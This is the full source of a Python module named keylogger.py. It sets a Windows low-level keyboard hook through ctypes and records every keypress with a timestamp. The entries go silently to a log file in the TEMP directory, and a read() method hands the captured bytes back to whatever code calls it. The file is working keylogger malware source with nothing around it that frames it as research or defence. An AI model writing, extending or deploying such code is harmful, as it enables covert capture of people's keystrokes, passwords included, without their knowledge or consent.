# keylogger.py
import ctypes, ctypes.wintypes, time, threading, os
from utils import now_ts

LOG_FILE = os.path.join(os.environ.get("TEMP", "."), "kl.log")

class KeyLogger:
    def __init__(self):
        self.buf = []
        self.running = False

    def _hook(self):
        user32 = ctypes.windll.user32
        WH_KEYBOARD_LL = 13
        WM_KEYDOWN = 0x0100

        class KBD(ctypes.Structure):
            _fields_ = [("vkCode", ctypes.wintypes.DWORD),
                        ("scanCode", ctypes.wintypes.DWORD),
                        ("flags", ctypes.wintypes.DWORD),
                        ("time", ctypes.wintypes.DWORD),
                        ("dwExtraInfo", ctypes.POINTER(ctypes.c_ulong))]

        def proc(nCode, wParam, lParam):
            if nCode == 0 and wParam == WM_KEYDOWN:
                k = ctypes.cast(lParam, ctypes.POINTER(KBD)).contents
                self.buf.append(f"{time.time():.0f} {k.vkCode}\n")
                if len(self.buf) > 50:
                    self._flush()
            return user32.CallNextHookEx(None, nCode, wParam, lParam)

        HOOKPROC = ctypes.WINFUNCTYPE(ctypes.c_int, ctypes.c_int,
                                      ctypes.wintypes.WPARAM, ctypes.wintypes.LPARAM)
        self._proc = HOOKPROC(proc)
        hook = user32.SetWindowsHookExA(WH_KEYBOARD_LL, self._proc, None, 0)
        msg = ctypes.wintypes.MSG()
        while self.running and user32.GetMessageA(ctypes.byref(msg), None, 0, 0):
            user32.TranslateMessage(ctypes.byref(msg))
            user32.DispatchMessageA(ctypes.byref(msg))
        user32.UnhookWindowsHookEx(hook)

    def _flush(self):
        try:
            with open(LOG_FILE, "a", encoding="utf-8") as f:
                f.writelines(self.buf)
            self.buf.clear()
        except Exception:
            pass

    def start(self):
        self.running = True
        threading.Thread(target=self._hook, daemon=True).start()

    def stop(self):
        self.running = False
        self._flush()

    def read(self) -> bytes:
        try:
            return open(LOG_FILE, "rb").read()
        except Exception:
            return b""
